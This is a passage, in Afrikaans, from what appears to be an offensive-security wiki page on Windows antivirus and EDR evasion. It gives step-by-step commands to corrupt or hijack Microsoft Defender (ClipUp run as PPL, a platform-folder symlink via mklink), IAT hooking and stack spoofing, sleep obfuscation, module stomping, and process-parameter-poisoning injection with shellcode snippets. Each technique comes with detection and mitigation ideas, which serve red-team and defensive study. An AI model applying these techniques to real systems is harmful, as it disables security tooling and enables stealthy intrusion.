- ’n Versoenbare beskermingsvlak moet aangevra word wat by die binêre lêer se ondertekenaar pas (bv. `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` vir teenwanware-ondertekenaars, `PROTECTION_LEVEL_WINDOWS` vir Windows-ondertekenaars). Verkeerde vlakke sal veroorsaak dat die skepping misluk.

Sien ook hier ’n breër inleiding tot PP/PPL en LSASS-beskerming:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Lanseernutsgoed
- Oopbron-helper: CreateProcessAsPPL (kies beskermingsvlak en stuur argumente aan die teiken-EXE aan):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Gebruikspatroon:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN-primitief: ClipUp.exe
- Die ondertekende stelselbinêre lêer `C:\Windows\System32\ClipUp.exe` begin homself en aanvaar ’n parameter om ’n loglêer na ’n pad te skryf wat deur die aanroeper gespesifiseer word.
- Wanneer dit as ’n PPL-proses geloods word, vind die lêerskrywing met PPL-ondersteuning plaas.
- ClipUp kan nie paaie met spasies ontleed nie; gebruik 8.3-kortpaaie om na normaalweg beskermde liggings te verwys.

8.3-kortpadhelpers
- Lys kortname: `dir /x` in elke ouergids.
- Lei ’n kortpad in cmd af: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Misbruiksketting (abstrak)
1) Begin die PPL-geskikte LOLBIN (ClipUp) met `CREATE_PROTECTED_PROCESS` deur ’n lanseerder te gebruik (bv. CreateProcessAsPPL).
2) Gee die ClipUp-logpadargument deur om lêerskepping in ’n beskermde AV-gids af te dwing (bv. Defender Platform). Gebruik 8.3-kortname indien nodig.
3) As die teikenbinêre lêer normaalweg deur die AV oopgemaak/gesluit word terwyl dit loop (bv. MsMpEng.exe), skeduleer die skrywing tydens selflaai, voordat die AV begin, deur ’n outomaties-beginnende diens te installeer wat betroubaar vroeër loop. Bevestig die selflaaivolgorde met Process Monitor (selflaailogging).
4) Met herselflaai vind die PPL-ondersteunde skrywing plaas voordat die AV sy binêre lêers sluit, wat die teikenlêer beskadig en voorkom dat dit begin.

Voorbeeld-aanroep (paaie is vir veiligheid geredigeer/verkort):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Notas en beperkings
- Jy kan nie die inhoud beheer wat ClipUp skryf buiten die ligging nie; hierdie primitief is geskik vir beskadiging eerder as presiese inhoudsinvoeging.
- Vereis plaaslike administrateur/SYSTEM om ’n diens te installeer/te begin, asook ’n herselflaaivenster.
- Tydsberekening is kritiek: die teiken moenie oop wees nie; uitvoering tydens selflaai vermy lêersluitings.

Opsporing
- Proseskepping van `ClipUp.exe` met ongewone argumente, veral wanneer dit tydens selflaai deur nie-standaardlanseerders begin word.
- Nuwe dienste wat ingestel is om verdagte binêre lêers outomaties te begin en konsekwent voor Defender/AV te begin. Ondersoek dienskepping/-wysiging wat plaasvind voordat Defender nie meer kan begin nie.
- Lêerintegriteitsmonitering van Defender-binêre lêers/Platform-gidse; onverwagte lêerskeppings/-wysigings deur prosesse met beskermde-prosesvlae.
- ETW/EDR-telemetrie: let op prosesse wat met `CREATE_PROTECTED_PROCESS` geskep word en afwykende PPL-vlakgebruik deur nie-AV-binêre lêers.

Versagtingsmaatreëls
- WDAC/Code Integrity: beperk watter ondertekende binaries as PPL mag loop en onder watter ouerprosesse; blokkeer ClipUp-aanroepe buite wettige kontekste.
- Dienshigiëne: beperk die skep/wysiging van outomatiese begin-dienste en monitor manipulasie van die beginvolgorde.
- Verseker dat Defender se peuterbeskerming en vroeëbeginbeskerming geaktiveer is; ondersoek opstartfoute wat op korrupsie van binaries dui.
- Oorweeg dit om 8.3-kortnaamgenerering op volumes wat sekuriteitsnutsgoed huisves, te deaktiveer indien dit met jou omgewing versoenbaar is (toets deeglik).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Peutering met Microsoft Defender via ’n platformweergawe-vouersimboliese-skakel-kaping

Windows Defender kies die platform waarvandaan dit loop deur subvouers onder die volgende te enumereer:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Dit kies die subgids met die hoogste leksikografiese weergawestring (bv. `4.18.25070.5-0`) en begin dan die Defender-diensprosesse daarvandaan (terwyl die diens-/registerpaaie dienooreenkomstig opgedateer word). Hierdie keuse vertrou gidsinskrywings, insluitend gids-herontledingspunte (simboliese skakels). ’n Administrateur kan dit uitbuit om Defender na ’n pad te herlei waarop ’n aanvaller kan skryf en DLL-sylaai of diensontwrigting te bewerkstellig.<sup>[[21]](#references)[[22]](#references)</sup>

Voorvereistes
- Plaaslike administrateur (benodig om gidse/simboliese skakels onder die Platform-vouer te skep)
- Vermoë om te herlaai of Defender se platformherkeuse te aktiveer (diensherbegin tydens opstart)
- Slegs ingeboude nutsgoed word benodig (mklink)

Waarom dit werk
- Defender blokkeer skryfpogings in sy eie vouers, maar sy platformkeuse vertrou gidsinskrywings en kies die leksikografies hoogste weergawe sonder om te valideer of die teiken na ’n beskermde/vertroude pad wys.

Stap vir stap (voorbeeld)
1) Berei ’n skryfbare kloon van die huidige platformvouer voor, bv. `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Skep ’n gidssimboliese skakel met ’n hoër weergawe binne Platform wat na jou gids wys:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Aktiveer die keuse (herlaai word aanbeveel):
```cmd
shutdown /r /t 0
```
4) Verifieer dat MsMpEng.exe (WinDefend) vanaf die herleiende pad loop:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Jy behoort die nuwe prosespad onder `C:\TMP\AV\` te sien, en die dienskonfigurasie/register behoort daardie ligging te weerspieël.

Opsies ná uitbuiting
- DLL-sylaai/kode-uitvoering: Plaas/vervang DLL’s wat Defender vanaf sy toepassingsgids laai om kode in Defender se prosesse uit te voer. Sien die afdeling hierbo: [DLL-sylaai en -instaanbediening](#dll-sideloading--proxying).
- Diensdood/diensweiering: Verwyder die weergawe-simboliese skakel sodat die gekonfigureerde pad met die volgende begin nie oplos nie en Defender nie kan begin nie:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Let daarop dat hierdie tegniek nie op sigself voorregte-eskalasie bied nie; dit vereis administrateurregte.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>API/IAT-hooking + oproepstapel-vervalsing met PIC (Crystal Kit-styl)

Rooi spanne kan runtime-ontduiking uit die C2-inplanting en na die teikenmodule self verskuif deur sy Import Address Table (IAT) te haak en geselekteerde API’s deur aanvallerbeheerde, posisie-onafhanklike kode (PIC) te stuur. Dit veralgemeen ontduiking verder as die klein API-oppervlak wat baie kits blootstel (bv. CreateProcessA), en brei dieselfde beskerming uit na BOF’s en DLL’s ná uitbuiting.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Benadering op hoë vlak
- Stel ’n PIC-blob langs die teikenmodule op met ’n reflektiewe laaier (voorafgevoeg of as metgesel). Die PIC moet selfstandig en posisie-onafhanklik wees.
- Terwyl die gasheer-DLL laai, loop deur sy IMAGE_IMPORT_DESCRIPTOR en herstel die IAT-inskrywings vir geteikende invoere (bv. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) om na dun PIC-omhulsels te wys.
- Elke PIC-omhulsel voer ontduikings uit voordat dit die werklike API-adres aanroep. Tipiese ontduikings sluit in:
  - Geheuemaskering/-ontmaskering rondom die oproep (bv. enkripteer beacon-streke, RWX→RX, verander bladsynaam/-toestemmings) en herstel dit daarna.
  - Oproepstapel-vervalsing: konstrueer ’n onskadelike stapel en skakel oor na die teiken-API sodat oproepstapelontleding by verwagte rame uitkom.<sup>[[9]](#references)</sup>
- Voer vir versoenbaarheid ’n koppelvlak uit sodat ’n Aggressor-skrip (of ekwivalent) kan registreer watter API’s vir Beacon, BOF’s en DLL’s ná uitbuiting gehaak moet word.

Waarom IAT-hooking hier
- Werk vir enige kode wat die gehaakte invoer gebruik, sonder om gereedskapkode te wysig of daarop staat te maak dat Beacon spesifieke API’s as instaan gebruik.
- Dek DLL’s ná uitbuiting: deur LoadLibrary* te haak, kan jy moduleladings onderskep (bv. System.Management.Automation.dll, clr.dll) en dieselfde maskerings-/stapelontduiking op hul API-oproepe toepas.
- Herstel betroubare gebruik van opdragte ná uitbuiting wat prosesse skep teen opsporing wat op oproepstapels gebaseer is deur CreateProcessA/W te omhul.

Minimale IAT-haakskets (x64 C/C++-pseudokode)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Notas
- Pas die pleister toe ná herplasings/ASLR en voor die invoer vir die eerste keer gebruik word. Reflektiewe laaiers soos TitanLdr/AceLdr demonstreer hooking tydens die DllMain van die gelaaide module.
- Hou omhulsels klein en PIC-veilig; los die ware API op via die oorspronklike IAT-waarde wat jy voor die pleistering vasgelê het, of via LdrGetProcedureAddress.
- Gebruik RW → RX-oorgange vir PIC en vermy om skryfbare+uitvoerbare bladsye te laat voortbestaan.

Oproepstapel-vervalsingstompie
- PIC-stompies in Draugr-styl bou ’n vals oproepketting (terugkeeradresse binne onskadelike modules) en spring dan na die werklike API.
- Dit verydel opsporing wat kanonieke stapels van Beacon/BOF’s vir sensitiewe API’s verwag.
- Kombineer dit met stapelsny-/stapelsteektegnieke om binne die verwagte rame te land voordat die API-proloog begin.

Operasionele integrasie
- Plaas die reflektiewe laaier vooraan in post-ex-DLL's sodat die PIC en hooks outomaties geïnisialiseer word wanneer die DLL gelaai word.
- Gebruik ’n Aggressor-skrip om teiken-API's te registreer sodat Beacon en BOF's deursigtig by dieselfde ontduikingsroete baat vind, sonder kodeveranderinge.

Oorwegings vir opsporing/DFIR
- IAT-integriteit: inskrywings wat na adresse buite beelde (heap/anoniem) verwys; periodieke verifikasie van invoerwysers.
- Stapelafwykings: terugkeeradresse wat nie aan gelaaide beelde behoort nie; skielike oorgange na PIC buite beelde; onbestendige afstamming van RtlUserThreadStart.
- Laaiertelemetrie: skryfbewerkings binne die proses na die IAT; vroeë DllMain-aktiwiteit wat invoer-thunks wysig; onverwagte RX-streke wat tydens laai geskep word.
- Ontduiking van beeldlaai: as jy LoadLibrary* haak, monitor verdagte laaie van outomatiserings-/CLR-assemblies wat met geheuemaskeringsgebeure verband hou.

Verwante boublokke en voorbeelde
- Reflektiewe laaiers wat IAT-pleistering tydens laai uitvoer (bv. TitanLdr, AceLdr)
- Geheuemaskeringshooks (bv. simplehook) en stapelsny-PIC (stackcutting)
- PIC-stubs vir vervalsing van oproepstapels (bv. Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>IAT-hooking tydens invoer + slaapverduistering (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>IAT-hooks tydens invoer via ’n inwonende PICO

As jy ’n reflektiewe laaier beheer, kan jy invoere **tydens** `ProcessImports()` haak deur die laaier se `GetProcAddress`-wyser te vervang met ’n pasgemaakte oplosser wat hooks eerste nagaan:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Bou ’n **inwonende PICO** (aanhoudende PIC-objek) wat voortbestaan nadat die verbygaande laaier-PIC homself bevry het.
- Voer ’n `setup_hooks()`-funksie uit wat die laaier se invoeroplosser oorskryf (bv. `funcs.GetProcAddress = _GetProcAddress`).
- Slaan ordinale invoere in `_GetProcAddress` oor en gebruik ’n hash-gebaseerde hook-opsoek soos `__resolve_hook(ror13hash(name))`. As ’n hook bestaan, gee dit terug; anders delegeer na die werklike `GetProcAddress`.
- Registreer hook-teikens tydens skakeling met Crystal Palace-`addhook "MODULE$Func" "hook"`-inskrywings. Die hook bly geldig omdat dit binne die inwonende PICO woon.

Dit lewer **IAT-herleiding tydens invoer** sonder om die kodeafdeling van die gelaaide DLL ná laai te pleister.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Dwing haakbare invoere af wanneer die teiken PEB-deursoeking gebruik

Hooks tydens invoer word slegs geaktiveer as die funksie werklik in die teiken se IAT voorkom. As ’n module API's via ’n PEB-deursoeking + hash oplos (sonder ’n invoerinskrywing), dwing ’n werklike invoer af sodat die laaier se `ProcessImports()`-roete dit kan opspoor:

- Vervang die hash-gebaseerde uitvoeroplossing (bv. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) met ’n direkte verwysing soos `&WaitForSingleObject`.
- Die samesteller genereer ’n IAT-inskrywing, wat onderskepping moontlik maak wanneer die reflektiewe laaier invoere oplos.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Ekko-styl slaap-/ledigheidverduistering sonder om `Sleep()` te wysig

In plaas daarvan om `Sleep` te wysig, haak by die **werklike wag-/IPC-primitiewe** wat die inplantaat gebruik (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Vir lang wagtye, omhul die oproep in ’n Ekko-styl verduisteringsketting wat die geheuebeeld tydens ledigheid enkripteer:<sup>[[31]](#references)[[27]](#references)</sup>

- Gebruik `CreateTimerQueueTimer` om ’n reeks terugroepe te skeduleer wat `NtContinue` met vervaardigde `CONTEXT`-rame aanroep.
- Tipiese ketting (x64): stel die beeld op `PAGE_READWRITE` → enkripteer met RC4 via `advapi32!SystemFunction032` oor die volledige gekarteerde beeld → voer die blokkerende wag uit → dekripteer met RC4 → **herstel toestemmings per afdeling** deur PE-afdelings te deurloop → dui voltooiing aan.
- `RtlCaptureContext` verskaf ’n sjabloon-`CONTEXT`; kloon dit in verskeie rame en stel registers (`Rip/Rcx/Rdx/R8/R9`) om elke stap aan te roep.

Bedryfsdetail: gee “sukses” terug vir lang wagtye (bv. `WAIT_OBJECT_0`) sodat die oproeper voortgaan terwyl die beeld gemasker is. Hierdie patroon verberg die module tydens ledigheidsvensters vir skandeerders en vermy die klassieke “gewysigde `Sleep()`”-handtekening.

Opsporingsidees (telemetriegebaseer)
- Vlae van `CreateTimerQueueTimer`-terugroepe wat na `NtContinue` wys.
- `advapi32!SystemFunction032` wat op groot, aaneenlopende buffers ter grootte van ’n beeld gebruik word.
- `VirtualProtect` oor ’n groot reeks, gevolg deur pasgemaakte herstel van toestemmings per afdeling.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>CFG-registrasie tydens looptyd vir slaapverduisteringsgadgets

Op CFG-geaktiveerde teikens sal die eerste indirekte sprong na ’n middel-in-funksie-gadget soos `jmp [rbx]` of `jmp rdi` gewoonlik die proses laat omval met `STATUS_STACK_BUFFER_OVERRUN`, omdat die gadget nie in die CFG-metadata van die module voorkom nie. Om Ekko-/Kraken-styl-kettings aan die gang te hou binne geharde prosesse:<sup>[[30]](#references)</sup>

- Registreer elke indirekte bestemming wat die ketting gebruik met `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` en `CFG_CALL_TARGET_VALID`-inskrywings.
- Vir adresse binne gelaaide beelde (`ntdll`, `kernel32`, `advapi32`) moet die `MEMORY_RANGE_ENTRY` by die **beeldbasis** begin en die **volledige beeldgrootte** dek.
- Vir handmatig gekarteerde/PIC/gestompte gebiede, gebruik eerder die **toewysingsbasis** en toewysingsgrootte.
- Merk nie net die versendingsgadget nie, maar ook uitvoere wat indirek bereik word (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, wag-/gebeurtenisstelseloproepe) en enige uitvoerbare afdelings onder beheer van die aanvaller wat indirekte teikens sal word.

Dit verander ROP-/JOP-styl-slaapkettings van “werk net in nie-CFG-prosesse” in ’n herbruikbare primitief vir `explorer.exe`, blaaiers, `svchost.exe` en ander eindpunte wat met `/guard:cf` saamgestel is.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>CET-veilige stapelvervalsing vir slapende drade

Volledige vervanging van `CONTEXT` is opvallend en kan op stelsels met CET Shadow Stack breek, omdat ’n vervalste `Rip` steeds met die hardeware-skadustapel moet ooreenstem. ’n Veiliger patroon vir slaapmaskering is:<sup>[[30]](#references)</sup>

- Kies ’n ander draad in dieselfde proses en lees sy `NT_TIB`-/TEB-stapelgrense (`StackBase`, `StackLimit`) via `NtQueryInformationThread`.
- Rugsteun die huidige draad se werklike TEB/TIB.
- Vang die werklike slaapkonteks vas met `GetThreadContext`.
- Kopieer **slegs** die werklike `Rip` na die vervalste konteks en laat die vervalste `Rsp`/stapeltaat ongeskonde.
- Kopieer gedurende die slaapvenster die vervalste draad se `NT_TIB` na die huidige TEB sodat stapelwandelaars binne ’n wettige stapelreeks kan afwikkel.
- Nadat die wag verby is, herstel die oorspronklike TIB en draadkonteks.

Dit behou ’n CET-konsekwente instruksiewyser terwyl dit EDR-stapelwandelaars mislei wat TEB-stapelmetadata vertrou om afwikkelings te valideer.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>APC-gebaseerde alternatief: Kraken Mask

As tydtouversending te herkenbaar is, kan dieselfde slaap-enkripteer-vervals-herstel-volgorde vanuit ’n opgeskorte helperdraad uitgevoer word deur toustaande APC’s te gebruik:<sup>[[27]](#references)</sup>

- Skep ’n helperdraad met `NtTestAlert` as toegangspunt.
- Plaas voorbereide `CONTEXT`-rame/APC’s in die tou met `NtQueueApcThread` en verwerk hulle met `NtAlertResumeThread`.
- Stoor die kettingtoestand op die hoop eerder as op die helperstapel om te voorkom dat die verstekdraadstapel van 64 KB uitgeput raak.
- Gebruik `NtSignalAndWaitForSingleObject` om die begingebeurtenis atomies aan te dui en te blokkeer.
- Skort die hoofdraad op voordat die TIB/konteks herstel word (`NtSuspendThread` → herstel → `NtResumeThread`) om die wedrentydvenster te verklein waarin ’n skandeerder ’n gedeeltelik herstelde stapel kan opmerk.

Dit vervang die `CreateTimerQueueTimer` + `NtContinue`-handtekening met ’n helperdraad-/APC-handtekening, terwyl dieselfde RC4-maskering- en stapelvervalsingsdoelwitte behoue bly.

Bykomende opsporingsidees
- `NtSetInformationVirtualMemory` met `VmCfgCallTargetInformation` kort voor slaap, wag of APC-versending.
- `GetThreadContext`/`SetThreadContext` rondom `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` of `ConnectNamedPipe`.
- `NtQueryInformationThread` gevolg deur direkte skryfbewerkings na die huidige draad se TEB/TIB-stapelgrense.
- `NtQueueApcThread`/`NtAlertResumeThread`-kettings wat indirek `SystemFunction032`, `VirtualProtect` of helpers vir herstel van afdelingstoestemmings bereik.
- Herhaalde gebruik van kort gadget-handtekeninge soos `FF 23` (`jmp [rbx]`) of `FF E7` (`jmp rdi`) as versendingsdraaipunte binne ondertekende modules.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Presisie-modulebesmetting

Modulebesmetting voer loonvragte uit die **`.text`-afdeling van ’n DLL uit wat reeds binne die teikenproses gekarteer is** , eerder as om ooglopende private uitvoerbare geheue toe te ken of ’n nuwe opofferings-DLL te laai. Die oorskryfdoelwit moet ’n **gelaaide, skyfgebaseerde beeld** wees waarvan die kodegebied die loonvrag kan akkommodeer sonder om kodepaaie te beskadig wat die proses steeds nodig het.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Betroubare doelwitkeuse

Naiëwe modulebesmetting met algemene modules soos `uxtheme.dll` of `comctl32.dll` is broos: die DLL is moontlik nie in die afgeleë proses gelaai nie, en ’n kodegebied wat te klein is, sal die proses laat omval. ’n Betroubaarder werkvloei is:

1. Enumereer die teikenproses se modules en hou ’n **insluitlys met slegs name** van DLL’s wat reeds gelaai is.
2. Bou eers die loonvrag en teken die **presiese grootte in grepe** aan.
3. Deursoek kandidaat-DLL’s op skyf en vergelyk die PE-afdeling se **`.text` `Misc_VirtualSize`** met die loonvraggrootte. Dit is belangriker as die lêergrootte, omdat dit die grootte van die uitvoerbare afdeling weerspieël **wanneer dit in geheue gekarteer word**.
4. Ontleed die **Export Address Table (EAT)** en kies ’n RVA van ’n uitgevoerde funksie as die stomp-beginverskuiwing.
5. Bereken die **ontploffingsradius**: as die loonvrag die gekose funksie se grens oorskry, sal dit aangrensende uitvoere wat daarna in geheue gerangskik is, oorskryf.

Tipiese verkennings-/keusehulpmiddels wat in die praktyk voorkom:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Operasionele aantekeninge
- Verkies DLL’s wat **reeds gelaai is** in die afgeleë proses om die telemetrie van `LoadLibrary`/onverwagte beeldlaaie te vermy.
- Verkies uitvoere wat die teikentoepassing selde uitvoer; anders kan normale kodepaaie die gestompte grepe tref voor of ná draadwerk geskep word.
- Groot inplantings vereis dikwels dat die inbedding van dopkode verander word van ’n stringletterlike na ’n **grepe-skikking/initialiseerder met krulhakies** , sodat die volle buffer korrek in die inspuiter se bronkode voorgestel word.

Idees vir opsporing
- Afgeleë skryfbewerkings na **uitvoerbare bladsye wat deur ’n beeldlêer gerugsteun word** (`MEM_IMAGE`, `PAGE_EXECUTE*`) in plaas van die meer algemene private RWX/RX-toekennings.
- Uitvoertoegangspunte waarvan die grepe in geheue nie meer ooreenstem met die rugsteunlêer op skyf nie.
- Afgeleë drade of konteksverskuiwings wat uitvoering begin binne ’n wettige DLL-uitvoer waarvan die eerste grepe onlangs gewysig is.
- Verdagte reekse van `VirtualProtect(Ex)` / `WriteProcessMemory` teen DLL-`.text`-bladsye, gevolg deur draadwerkskepping.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Vergiftiging van prosesparameters (P3)

Vergiftiging van prosesparameters (P3) is ’n **prosesinspuitings-/EDR-ontduikingstegniek** wat die klassieke afgeleë skryfpad (`VirtualAllocEx` + `WriteProcessMemory`) vermy. In plaas daarvan om grepe na ’n reeds lopende teiken te kopieer, misbruik dit die feit dat Windows **geselekteerde `CreateProcessW`-opstartparameters na die kindproses kopieer** en dit binne `PEB->ProcessParameters` stoor. (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Vergiftigbare draers wat deur `CreateProcessW` gekopieer word

Nuttige draers is:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (met `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Praktiese beperkings op draers:

- `lpCommandLine` moet na **skryfbare geheue** wys vir `CreateProcessW`, en is beperk tot **32 767 Unicode-karakters** , insluitend die nulterminator.
- `lpEnvironment` moet ’n Unicode-omgewingsblok wees van opeenvolgende `NAME=VALUE\0`-stringe wat deur ’n ekstra `\0` beëindig word.
- `lpReserved` is amptelik gereserveer, dus moet die `ShellInfo`-kartering as ’n implementeringsdetail eerder as ’n stabiele, gedokumenteerde kontrak beskou word.

Dit maak normale prosesskepping die **lading-oordragprimitief**. Die operateur skep die kindproses met aanvallerbeheerde opstartdata en laat Windows die kopie tussen prosesse uitvoer.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Afstandsoekvloei sonder afstandskryf-API’s

Nadat die kind geskep is, spoor die gekopieerde buffer op met **leesalleen** -primitiewe:

1. `NtQueryInformationProcess(ProcessBasicInformation)` → haal `PROCESS_BASIC_INFORMATION.PebBaseAddress` op
2. Lees die afgeleë `PEB`
3. Volg `PEB.ProcessParameters`
4. Lees `RTL_USER_PROCESS_PARAMETERS`
5. Gebruik die gekose wyser:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Minimale vloei:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Voer die gekopieerde parameterbuffer uit

Die gekopieerde parametergebied is gewoonlik `RW`, nie uitvoerbaar nie. ’n Algemene P3-ketting is:

1. Skep die proses normaalweg (nie opgeskort nie)
2. Maak die gekose parameterbladsy uitvoerbaar met `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Hergebruik die hoofdraddraadhandvatsel wat reeds in `PROCESS_INFORMATION` teruggestuur is
4. Herlei uitvoering met `NtSetContextThread` (`CONTEXT_CONTROL`, skryf `RIP` oor)

Anders as klassieke werkvloeie vir draadoorname, vereis dit **nie** `SuspendThread` / `ResumeThread` nie; die konteks kan direk op die teruggestuurde hoofdraddraadhandvatsel verander word.

Dit vermy verskeie API’s wat algemeen vir inspuiting gemonitor word:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- dikwels ook `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Nulgreepbeperking en gefaseerde dopkode

Al drie draers is **string- of stringagtige data**, dus word ’n rou lading wat `0x00` bevat tydens oordrag afgekap. ’n Praktiese oplossing is ’n **nulvrye eerste fase** wat konstantes tydens looptyd rekonstrueer en daarna ’n arbitrêre tweede fase laai.

’n Eenvoudige patroon is XOR-gebaseerde konstantesintese:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Hiermee kan die eerste fase stapelstringe, API-argumente, DLL-paaie of ’n tweede-fase-dopkodelaaier bou sonder om nulgrepe in die oorgedraagde parameter in te sluit.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Stapelgebaseerde API-aanroepe vanaf die eerste fase

Wanneer die eerste stadium API’s soos `LoadLibraryA` moet aanroep, kan dit:

- die string/buffer op die teiken se stapel plaas
- die **32-greep x64-skaduruimte** reserveer
- `RCX`, `RDX`, `R8`, `R9` op konstantes of `RSP`-relatiewe wysers instel
- `RSP` **16-greep-belyn** hou voor die oproep

’n Tweede stadium kan dan vanaf die stapel na ’n `PAGE_READWRITE`-toekenning gekopieer word, met `VirtualProtect` na `PAGE_EXECUTE_READ` verander word en daarnaartoe gespring word, wat ’n direkte RWX-toekenning vermy.

### <span class="translation-source-anchor" id="detection-ideas"></span>Idees vir opsporing

Goeie geleenthede om na op te let wat die outeurs noem:

- `VirtualProtectEx` / `NtProtectVirtualMemory` wat **prosesparameterbladsye uitvoerbaar maak**
- daardie beskermingsverandering, gevolg deur `SetThreadContext` / `NtSetContextThread`
- afgeleë leesbewerkings van `PEB` en daarna `RTL_USER_PROCESS_PARAMETERS`
- ongewoon lang / hoë-entropie-`lpCommandLine`-, `lpEnvironment`- of `STARTUPINFO.lpReserved`-waardes tydens prosesskepping

### <span class="translation-source-anchor" id="notes"></span>Notas

- P3 is ’n **truuk vir kru proses-oordrag**, nie op sigself ’n volledige uitvoeringsprimitief nie: die gekopieerde parameter benodig steeds ’n verandering van uitvoertoestemming en ’n metode om uitvoering te herlei.
- `RtlCreateProcessReflection` / Dirty Vanity is deur die outeurs oorweeg, maar verwerp omdat dit intern verdagte primitiewe soos `NtWriteVirtualMemory` en `NtCreateThreadEx` aanroep.

Vir die aflewering van loonvragte in ’n **bestaande** Windows-proses via draadbeskrywings, gevolg deur die kaping van ’n wagtende draad se terugkeeradres, sien [Draadnaam-aanroeping en kaping van wagtende drade](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Konsolestandaardinvoerpypinspuiting

’n Interaktiewe konsolekindproses kan ook as die **oordragprimitief vir ’n loonvrag** gebruik word. Die inspuiter herlei die kind se standaardinvoer na ’n pyp en stuur ’n merker gevolg deur dopkode. Nadat die konsoleprogram die data in sy eie private geheue gelees het, vind die inspuiter daardie buffer, maak dit uitvoerbaar en herlei ’n kinddraad daarheen. Dit vermy `VirtualAllocEx` en `WriteProcessMemory`, maar dit is steeds prosisinspuiting eerder as ’n algemene EDR-omseiling.<sup>[[41]](#references)</sup>

